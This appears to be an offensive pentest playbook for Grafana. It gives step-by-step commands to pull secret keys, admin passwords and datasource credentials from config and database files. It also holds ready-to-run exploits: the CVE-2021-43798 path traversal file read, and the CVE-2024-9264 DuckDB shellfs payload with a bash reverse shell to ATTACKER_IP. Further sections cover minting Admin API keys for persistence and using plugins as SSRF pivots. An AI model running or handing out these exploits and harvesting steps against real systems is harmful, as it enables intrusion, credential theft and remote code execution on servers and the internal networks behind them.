# Grafana Field Playbook

Operational notes for testing Grafana instances: recon, credential/datasource harvesting, plugin surface, and specific CVE paths. Every command assumes a target reachable as `http://grafana.target` — substitute scheme/host/port as needed.

---

## Target profiling via /api/health

**When to use:** First request on any Grafana target. Maps the exact build to advisories and confirms you are talking to Grafana (not a login portal or proxy error page).

**Actions:**

1. Query the health endpoint.
2. Read `version`, `commit`, and `database` fields.
3. Cross-check `version` against the CVE-specific preconditions below before attempting version-gated exploits.

```bash
curl -s http://grafana.target/api/health
```

| Field | Use |
|---|---|
| `version` | Select applicable CVEs, plugin API compatibility |
| `commit` | Pin exact build when version string is ambiguous |
| `database` | DBMS flavor (sqlite/postgres/mysql) — affects grafana.db access |

4. If `database` is not `sqlite`, the local `grafana.db` path may not exist; the same SQL queries still apply against the remote DB if you have access.

---

## Configuration file discovery and secret_key recovery

**When to use:** You have host or filesystem access (shell, container, or a file-read primitive such as the plugin static-route traversal). `secret_key` unlocks every encrypted datasource password.

**Actions:**

1. Locate the main config. Debian/RPM default: `/etc/grafana/grafana.ini`. Containers and custom installs often differ — check `/etc/grafana/`, `/usr/share/grafana/`, and `/etc/grafana/provisioning/`.
2. Extract sensitive fields:

```bash
grep -Ei 'admin_user|admin_password|secret_key|smtp|oauth|token|renderer' /etc/grafana/grafana.ini
```

3. Note the `secret_key` value verbatim; you need it to decrypt stored datasource credentials.
4. Check whether `secret_key` is blank. A blank/unset key means Grafana generated a random key at first start and stored it in the database (`secrets` table) — recover it there rather than from the ini.

| Location | Contains |
|---|---|
| `grafana.ini` | `admin_user`, `admin_password`, `secret_key`, OAuth, SMTP creds, renderer tokens |
| `/var/lib/grafana/grafana.db` | Default SQLite DB (container/custom installs may relocate) |
| `/var/lib/grafana/plugins/` | Installed plugin code (default; `paths.plugins` may change it) |
| `/etc/grafana/provisioning/datasources/*.yaml` | Provisioned datasource definitions |
| `/etc/grafana/provisioning/plugins/*.yaml` | Provisioned plugin config |

5. If you move or replay the database into another Grafana instance, reuse the same `secret_key`; otherwise stored datasource passwords/tokens will not decrypt.

---

## Provisioning file and environment-variable expansion disclosure

**When to use:** Host access, and you want to find reusable credentials and internal endpoints without touching the DB.

**Actions:**

1. Read all provisioning YAML.
2. Treat `$VAR` / `${VAR}` references as a list of environment variable names to hunt for in the host environment or container config.
3. Cross-reference resolved values with the datasource inventory.

```bash
grep -R -n -E '\$[A-Za-z_][A-Za-z0-9_]*' /etc/grafana/provisioning/
cat /etc/grafana/provisioning/datasources/*.yaml
cat /etc/grafana/provisioning/plugins/*.yaml
```

---

## Datasource and user enumeration from grafana.db

**When to use:** Filesystem access to the SQLite database. Fastest route to internal endpoints, admin accounts, and dashboard mapping.

**Actions:**

1. Open the database read-only.

```bash
sqlite3 /var/lib/grafana/grafana.db
```

2. Run the recon queries.

```sql
.tables
.schema data_source
SELECT id,org_id,name,type,url,access,is_default,json_data FROM data_source;
SELECT id,org_id,uid,login,email,is_admin FROM user;
SELECT id,org_id,uid,name,slug FROM dashboard;
```

3. Extract the `secureJsonData` secrets and the `secret_key` used to encrypt them:

```sql
SELECT id,name,type,secureJsonFields FROM data_source;
SELECT name,value FROM secrets;
```

4. Classify findings:

| Field | Interpretation |
|---|---|
| `url` | Internal host/tenant endpoints — pivot target |
| `type` | Backend datasource plugin — pick matching SSRF/auth techniques |
| `access` | `proxy` = server-side proxy access; `direct` = browser-side only |
| `json_data` | Non-secret config: auth mode, header names, AWS region, index, tenant |
| `is_admin` | Privileged local account for Grafana login |
| `is_default` | Datasource used implicitly by panels/alerting |

5. Note `secureJsonFields`: keys whose values are stored encrypted.

---

## Browser-side datasource disclosure via grafanaBootData

**When to use:** You have a Viewer session, or anonymous access is enabled. Zero-touch recon of non-secret datasource config.

**Actions:**

1. Open the Grafana UI in a browser.
2. Open DevTools → Console.
3. Read the boot data object.

```js
copy(JSON.stringify(window.grafanaBootData))
```

4. Extract `bootData.settings` (feature toggles), `datasources` (id, name, type, url, jsonData), `navTree`, and `user` / `orgId`.
5. Remember the split: `jsonData` is browser-visible; `secureJsonData` is encrypted server-side and unreadable from the browser after the datasource is saved. A browser session alone yields recon, not credentials.

---

## Plugin inventory and plugin-based SSRF surface

**When to use:** Any access level. Plugins proxy HTTP and touch local files/databases, expanding reach into internal networks.

**Actions:**

1. Enumerate installed plugin IDs via the API.

```bash
curl -s http://grafana.target/api/plugins | jq '.[].id'
```

2. Enumerate on disk when you have host access.

```bash
ls -1 /var/lib/grafana/plugins/
```

3. Identify proxy-style plugins (Infinity, JSON API, Graphite, SimpleJSON, Prometheus, Elasticsearch, Loki) — these accept a URL/body and can be abused for SSRF and internal API access.
4. For each candidate, test whether it performs server-side fetches and whether it follows redirects, then pivot to the discovered internal endpoints.

---

## CVE-2021-43798 — plugin static-route path traversal (pre-auth file read)

**When to use:** Unpatched Grafana **8.0.0-beta1 through 8.3.0** (inclusive). Pre-auth. Works when the request reaches Grafana unnormalized.

**Preconditions:**

- Version in the affected range; confirm via `/api/health`.
- No reverse proxy/CDN that normalizes `../` before forwarding. If a proxy collapses the path, the request returns 404 and the bug appears patched — retest against the origin IP directly.
- The target plugin ID must be installed. Every instance ships built-ins (`alertlist`, `annolist`, `barchart`, `dashlist`, `prometheus`, `mysql`, `postgres`, `loki`, `text`), so no enumeration needed.

**Actions:**

1. Confirm the version.
2. Request the traversal path with `--path-as-is` so curl does not normalize it locally.
3. Read the target file.

```bash
curl -s http://grafana.target/api/health
curl -s --path-as-is "http://grafana.target/public/plugins/alertlist/../../../../../../../../etc/passwd"
curl -s --path-as-is "http://grafana.target/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini"
```

4. Read `grafana.ini` first (recover `secret_key`), then pull the database if reachable.
5. Continue with the datasource/secret enumeration sections.

---

## CVE-2024-9264 — SQL Expressions (DuckDB shellfs) post-auth RCE / LFI

**When to use:** Any authenticated user (VIEWER or higher) on a Grafana instance with SQL Expressions enabled and `duckdb` on the server PATH.

**Preconditions:**

- `expressions.enabled = true` in `grafana.ini`.
- `duckdb` binary resolvable in the server's PATH (`which duckdb` on host, or infer from server responses).
- Grafana v9+ (envelope encryption era is unrelated; this CVE applies broadly to enabled SQL Expressions). Check the advisory for the exact affected range of your build.
- Any valid session — VIEWER is sufficient; no admin needed.

**Impact:** Code execution as the Grafana OS user (commonly `grafana`; sometimes `root` in containers) or arbitrary local file read.

**Actions:**

1. Confirm SQL Expressions is enabled.

```bash
curl -s -b 'grafana_session=COOKIE' http://grafana.target/api/admin/settings | jq '.settings.expressions'
```

2. Check the API docs / Swagger for the expression endpoints.

```bash
curl -s http://grafana.target/swagger-ui/
```

3. Open the SQL Expressions feature in the UI, or POST to the datasource expression endpoint with the payload below.
4. Run the two-stage exploit: install + load the community extension, execute a command through the pipe-backed virtual file, then read the captured output back.

```sql
-- 1) Prepare shellfs and run command
SELECT 1; INSTALL shellfs FROM community; LOAD shellfs;
SELECT * FROM read_csv('CMD >/tmp/grafana_cmd_output 2>&1 |');
-- 2) Read the output back
SELECT content FROM read_blob('/tmp/grafana_cmd_output');
```

5. Replace `CMD` with the desired command. For pure file read (LFI), use DuckDB file functions (`read_csv`, `read_blob`, `read_text`) on the local path instead of shell execution.

**Reverse shell variant:**

```
bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"
```

With a listener running:

```bash
nc -lnvp 443
```

6. Confirm the execution UID before assuming privileges.

```
id
```

7. Automated PoC (built on the `ten` framework):

```bash
# Confirm execution context and UID
python3 CVE-2024-9264.py -u -p -c id http://grafana.target
# Launch a reverse shell
python3 CVE-2024-9264.py -u -p \
-c 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"' \
http://grafana.target
```

**Note:** `uid=0(root)` means the Grafana process runs as root in this deployment. Do not generalize that to all containers.

---

## Envelope encryption and secret_key pairing (Grafana v9+)

**When to use:** You hold both `grafana.db` and `secret_key`, and want to decrypt stored datasource passwords.

**Actions:**

1. Since v9, Grafana encrypts database secrets with per-secret data encryption keys (DEKs); the DEKs are wrapped by a key encryption key (KEK) derived from `secret_key`.
2. Treat `grafana.db` + `secret_key` as a matched pair — one without the other is useless.
3. To reuse the credentials in a second instance, bring the pair together: same `secret_key` in the target's `grafana.ini`, then load the DB. Otherwise decryption fails silently and stored passwords/tokens read as garbage.

---

## Post-auth platform capabilities by role

**When to use:** You hold a session at any privilege level and want to widen access or persistence.

**Actions:**

1. List plugins and check whether your role permits installation.

```bash
curl -s -b 'grafana_session=COOKIE' http://grafana.target/api/plugins | jq '.[].id'
```

2. Test user invitation (requires Editor/Admin depending on org settings).
3. Generate API keys / service account tokens and record the token values — they bypass password policy and remain valid until revoked.

```bash
curl -s -b 'grafana_session=COOKIE' -X POST http://grafana.target/api/auth/keys -H 'Content-Type: application/json' -d '{"name":"key1","role":"Admin"}'
```

4. Enumerate organizations and users; cross-reference `is_admin` accounts found in `grafana.db` with the ones reachable via API.

---

## Client-side traversal and open-redirect chain (2025)

**When to use:** A Grafana deployment that is patched for server-side traversal but exposes plugin assets, dashboard script loaders, or token-rotation redirects.

**Actions:**

1. Target plugin asset URLs, dashboard script/snapshot loaders, and auth token-rotation endpoints for client-side path traversal.
2. Confirm any redirect parameter pointing at an external host for open-redirect behavior; check whether it is reflected in a way that grants a token or session.
3. Chain the two: use the open redirect to land on a traversal-capable endpoint so the client fetches and discloses local content.
4. Validate findings against the generic client-side traversal and open-redirect methodologies — the Grafana-specific contribution is the endpoint list, not a new primitive.

---

## Collection priority checklist

| Priority | Action | Command / location | Output |
|---|---|---|---|
| 1 | Build + version | `/api/health` | `version`, `commit`, `database` |
| 2 | Config | `/etc/grafana/grafana.ini` | `secret_key`, `admin_user`, `admin_password`, `expressions.enabled` |
| 3 | DB | `/var/lib/grafana/grafana.db` | datasource URLs, `json_data`, `is_admin` users, dashboards |
| 4 | Provisioning | `/etc/grafana/provisioning/**/*.yaml` | reusable creds, env var names |
| 5 | Plugins | `/api/plugins`, `/var/lib/grafana/plugins/` | proxy plugins → SSRF pivots |
| 6 | Browser | `window.grafanaBootData` | non-secret datasource recon for Viewer/anonymous |
| 7 | CVE-2021-43798 | unnormalized `/public/plugins/<id>/../../..` | arbitrary file read (≤8.3.0) |
| 8 | CVE-2024-9264 | SQL Expressions + `duckdb` | RCE/LFI as Grafana user |
